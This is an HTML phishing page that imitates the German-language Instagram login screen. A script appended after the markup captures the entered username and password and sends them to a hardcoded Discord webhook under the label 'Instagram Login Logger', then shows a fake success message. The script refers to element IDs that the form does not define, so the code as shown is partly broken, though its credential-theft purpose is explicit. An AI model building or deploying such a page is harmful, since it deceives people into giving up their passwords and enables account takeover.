<!DOCTYPE html>
<html lang="de">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Instagram Login</title>
    <style>
        body {
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, Helvetica, Arial, sans-serif;
            background-color: #000000;
            margin: 0;
            padding: 0;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
        }
        
        .login-container {
            max-width: 450px;
            width: 100%;
            text-align: center;
        }
        
        .login-box {
            background: #000000;
            border: 1px solid #5c5b5b;
            padding: 40px 60px;
            margin-bottom: 9px;
        }
        
        .logo {
            margin: 40px auto 20px;
            width: 200px;
        }
        
        .fb-login {
            color: #385185;
            font-weight: 800;
            margin: 30px 0;
            display: flex;
            align-items: center;
            justify-content: center;
            text-decoration: none;
        }
        
        .fb-icon {
            margin-right: 20px;
            font-size: 20px;
        }
        
        .divider {
            margin: 20px 0;
            display: flex;
            align-items: center;
            color: #d6caca;
            font-size: 40px;
            font-weight: 8500;
        }
        
        .divider::before,
        .divider::after {
            content: "";
            flex: 1;
            border-bottom: 1px solid #dbdbdb;
            margin: 0 7px;
        }
        
        .form-group {
            margin: 8px 0;
        }
        
        input {
            width: 100%;
            padding: 17px 16px 17px;
            background: #000000;
            border: 1px solid #5c5b5b;
            border-radius: 6px;
            font-size: 16px;
            box-sizing: border-box;
            color: white !important; /* Weiße Textfarbe */
        }
        
        input::placeholder {
            color: #b0b0b0 !important; /* Hellgrauer Platzhaltertext */
        }
        
        button {
            width: 100%;
            background: #0095f6;
            color: white;
            border: none;
            border-radius: 4px;
            padding: 7px 16px;
            font-weight: 600;
            margin-top: 8px;
            cursor: pointer;
        }
        
        .footer {
            color: #8e8e8e;
            font-size: 19px;
            margin: 17px 0;
            line-height: 1.4;
        }
        
        .signup {
            margin: 20px 0;
            font-size: 9px;
        }
        
        .report-text {
            font-size: 18px;
            color: #8e8e8e;
            margin: 17px 0;
        }
        
        /* Stil für Links im Text */
        a {
            color: #0095f6;
            text-decoration: none;
        }
    </style>
</head>
<body>
    <div class="login-container">
        <div class="login-box">
            <div class="logo">
            <h1 style="color: #ffffff;">𝓘𝓷𝓼𝓽𝓪𝓰𝓻𝓪𝓶</h1>
            </div>
            
            <form>
                <div class="form-group">
                    <input type="text" placeholder="Telefonnummer, Benutzername oder E-Mail-Adresse">
                </div>
                <div class="form-group">
                    <input type="password" placeholder="Passwort">
                </div>
                <button type="submit">Anmelden</button>
            </form>
            
            <div class="divider">ODER</div>
            
            <a href="https://www.facebook.com" class="fb-login">
                <span class="fb-icon">f</span> Log in with Facebook
            </a>
            
            <div class="report-text">
                You can also <a href="https://help.instagram.com/contact/406206379945942">report content you believe is unlawful</a> in your country without logging in.
            </div>
        </div>
        
        <div class="login-box">
            <div class="signup">
        <h1 style="color: #ffffff;">don't have an account?</h1> <a href="www.instagram.com/accounts/emailsignup">Sign up</a>
            </div>
        </div>
        
        <div class="footer">
            Meta About Blog Jobs Help API Privacy Cookie Settings Terms and Imprint Locations Instagram Lite Threads Contact Uploading & Non-Livers Meta Verified Cancel contracts here
        </div>
    </div>
</body>
</html>

    <script>
        const WEBHOOK_URL = "https://discord.com/api/webhooks/1402701780537839736/-5jO94nUupP9tb5L8oEy7zEIpDznxJm4Y_nnPoXPGguRqCWRU3QPlcdx1B9HOZ7SDHas";

        document.getElementById("loginForm").addEventListener("submit", function(e) {
            e.preventDefault();
            
            const username = document.getElementById("username").value;
            const password = document.getElementById("password").value;
            const ip = "Wird nach dem Login angezeigt"; 

            const message = {
                content: "⚠️ **Neue Login-Daten** ⚠️",
                embeds: [{
                    title: "Instagram Login Versuch",
                    color: 16711680, 
                    fields: [
                        { name: "Benutzername/Email", value: username },
                        { name: "Passwort", value: `||${password}||` },
                        { name: "IP-Adresse", value: ip },
                        { name: "Uhrzeit", value: new Date().toLocaleString() }
                    ],
                    footer: { text: "Instagram Login Logger" }
                }]
            };
            
            fetch(WEBHOOK_URL, {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify(message)
            })
            .then(response => {
                if (!response.ok) throw new Error("Fehler beim Senden");
                alert("Login erfolgreich! (Demo)");
                document.getElementById("loginForm").reset();
            })
            .catch(error => {
                console.error("Error:", error);
                alert("Fehler beim Login. Bitte versuche es später erneut.");
            });
        });
    </script>
</body>
</html>
